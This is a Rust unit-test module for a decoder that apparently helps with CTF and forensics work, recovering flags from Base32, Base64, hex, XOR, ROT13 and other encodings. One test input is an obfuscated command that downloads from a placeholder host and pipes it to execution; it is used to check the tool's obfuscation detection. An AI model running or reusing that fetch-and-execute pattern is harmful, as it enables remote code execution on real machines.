use super::*;

    #[test]
    fn auto_decodes_base32_base64_and_hex() {
        let sample = "b32: KJCUITCJJVEVI63NGRTTCY27MJ4XIMZVL5SDA3TUL5WDCM35\n\
                      b64: UkVETElNSVR7dGVzdF9iNjR9\n\
                      hex: 5245444c494d49547b6865787d";
        let decoded = auto_decode_findings(sample);
        assert!(decoded.contains("REDLIMIT{m4g1c_byt35_d0nt_l13}"));
        assert!(decoded.contains("REDLIMIT{test_b64}"));
        assert!(decoded.contains("REDLIMIT{hex}"));
    }

    #[test]
    fn recovers_flag_from_common_ocr_errors_in_base32() {
        let sample = "KICUITCIIVEVI63NGRTTCY27MJ4XIMZVL5SDA3TULSWDCM35";
        let decoded = auto_decode_findings(sample);

        assert!(decoded.contains("Base32 OCR candidate (verify)"));
        assert!(
            decoded.contains("REDLIMIT{m4g1c_byt35_d0nt_l13}"),
            "{decoded}"
        );
    }

    #[test]
    fn decodes_short_hex_from_key_value_marker() {
        let decoded = auto_decode_findings("# SIMULATED_CRON_PERSISTENCE marker=306b7d");
        assert!(decoded.contains("Hex: 306b7d -> 0k}"), "{decoded}");
        let b64 = auto_decode_findings(r#"$b = base64_decode("ZDNiXw==");"#);
        assert!(b64.contains("Base64: ZDNiXw== -> d3b_"), "{b64}");
    }

    #[test]
    fn recovers_flag_when_ocr_inserts_duplicate_confusable_char() {
        let sample = "KICUITCIIVEVI63NGRTTCY27MJ4XIMZVLS5SDA3TULSWDCM35";
        let decoded = auto_decode_findings(sample);

        assert!(decoded.contains("Base32 OCR candidate (verify)"), "{decoded}");
        assert!(decoded.contains("REDLIMIT{m4g1c_byt35_d0nt_l13}"), "{decoded}");
    }

    #[test]
    fn prioritizes_flag_and_kv_candidates_over_earlier_noise() {
        let noise = [
            "414141414141",
            "424242424242",
            "434343434343",
            "444444444444",
            "454545454545",
            "464646464646",
            "474747474747",
            "484848484848",
            "494949494949",
            "4a4a4a4a4a4a",
            "4b4b4b4b4b4b",
            "4c4c4c4c4c4c",
        ]
        .join(" ");
        let input = format!("{noise} marker=306b7d UkVETElNSVR7dGVzdF9iNjR9");
        let decoded = auto_decode_findings(&input);
        let lines: Vec<&str> = decoded.lines().collect();

        assert!(lines.len() <= MAX_DECODED_FINDINGS, "{decoded}");
        assert!(decoded.contains("REDLIMIT{test_b64}"), "{decoded}");
        assert!(decoded.contains("Hex: 306b7d -> 0k}"), "{decoded}");
    }

    #[test]
    fn sweeps_sql_byte_table_and_xor_hex_deterministically() {
        let plain = b"CTF{rust_pattern_sweep_ok}";
        let mut sql = String::from("CREATE TABLE token_store (seq INTEGER, val INTEGER);\n");
        // Insert out-of-order with linear XOR (i * 37) & 0xFF
        for (i, &b) in plain.iter().enumerate().rev() {
            let enc = b ^ ((i * 37) & 0xFF) as u8;
            sql.push_str(&format!("INSERT INTO token_store VALUES ({i}, {enc});\n"));
        }
        let decoded_sql = auto_decode_findings(&sql);
        assert!(
            decoded_sql.contains("CTF{rust_pattern_sweep_ok}"),
            "{decoded_sql}"
        );
        assert!(
            decoded_sql.contains("XOR((i*37+0)&0xFF)"),
            "{decoded_sql}"
        );

        // Single-byte XOR hex blob
        let hex_plain = b"FLAG{hex_xor_42}";
        let hex_enc: String = hex_plain
            .iter()
            .map(|b| format!("{:02x}", b ^ 0x42))
            .collect();
        let decoded_hex = auto_decode_findings(&format!("payload={hex_enc}"));
        assert!(decoded_hex.contains("FLAG{hex_xor_42}"), "{decoded_hex}");
        assert!(decoded_hex.contains("XOR(0x42)"), "{decoded_hex}");
    }

    #[test]
    fn reassembles_out_of_order_indexed_fragments_and_decodes_base64() {
        // Base64 of "CTF{frag_test_ok}" is "Q1RGe2ZyYWdfdGVzdF9va30="
        let log = "\
[09:15:35] 10.0.0.1 -> 1.2.3.4 GET /api | X-Frag: 2/3:dGVzdF9va30=\n\
[09:15:33] 10.0.0.1 -> 1.2.3.4 GET /api | X-Frag: 0/3:Q1RGe2Zy\n\
[09:15:34] 10.0.0.1 -> 1.2.3.4 GET /api | X-Frag: 1/3:YWdf\n";
        let decoded = auto_decode_findings(log);
        assert!(decoded.contains("CTF{frag_test_ok}"), "{decoded}");
        assert!(decoded.contains("Reassembled (3/3 fragments, Base64)"), "{decoded}");
    }

    #[test]
    fn decodes_extended_encodings_ciphers_and_obfuscation_markers() {
        // Binary of "FLAG"
        let bin = "01000110010011000100000101000111";
        let d_bin = auto_decode_findings(&format!("b={bin}"));
        assert!(d_bin.contains("Binary:") && d_bin.contains("FLAG"), "{d_bin}");

        // ROT13 of "CTF{rot_ok}" -> "PGS{ebg_bx}"
        let d_rot = auto_decode_findings("tok=PGS{ebg_bx}");
        assert!(d_rot.contains("ROT-13") && d_rot.contains("CTF{rot_ok}"), "{d_rot}");

        // Unicode escape of "FLAG"
        let d_uni = auto_decode_findings(r"s=\u0046\u004c\u0041\u0047");
        assert!(d_uni.contains("UnicodeEscape") && d_uni.contains("FLAG"), "{d_uni}");

        // HTML entity
        let d_html = auto_decode_findings("x=&#x46;&#x4c;&#x41;&#x47;");
        assert!(d_html.contains("HTMLEntity") && d_html.contains("FLAG"), "{d_html}");

        // Cross-OS script obfuscation marker
        let d_obf = auto_decode_findings("curl${IFS}http://evil.local | I`E`X");
        assert!(d_obf.contains("ScriptObfuscation") && d_obf.contains("${IFS}") && d_obf.contains("backtick"), "{d_obf}");
    }
